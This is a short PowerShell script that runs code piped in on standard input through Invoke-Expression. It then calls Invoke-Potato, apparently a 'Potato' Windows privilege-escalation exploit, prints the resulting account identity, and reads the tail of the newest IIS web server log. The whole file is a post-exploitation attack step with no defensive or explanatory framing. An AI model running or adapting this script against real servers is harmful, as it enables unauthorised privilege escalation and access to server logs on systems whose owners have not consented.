
$script = [Console]::In.ReadToEnd()
Invoke-Expression $script
Invoke-Potato
Write-Output ('TOKEN:' + (whoami))
$f = Get-ChildItem C:\inetpub\logs\LogFiles\W3SVC1 -Filter 'u_ex*.log' | Select-Object -Last 1
Write-Output ('LOG:' + $f.Name)
Get-Content $f.FullName | Select-Object -Last 25
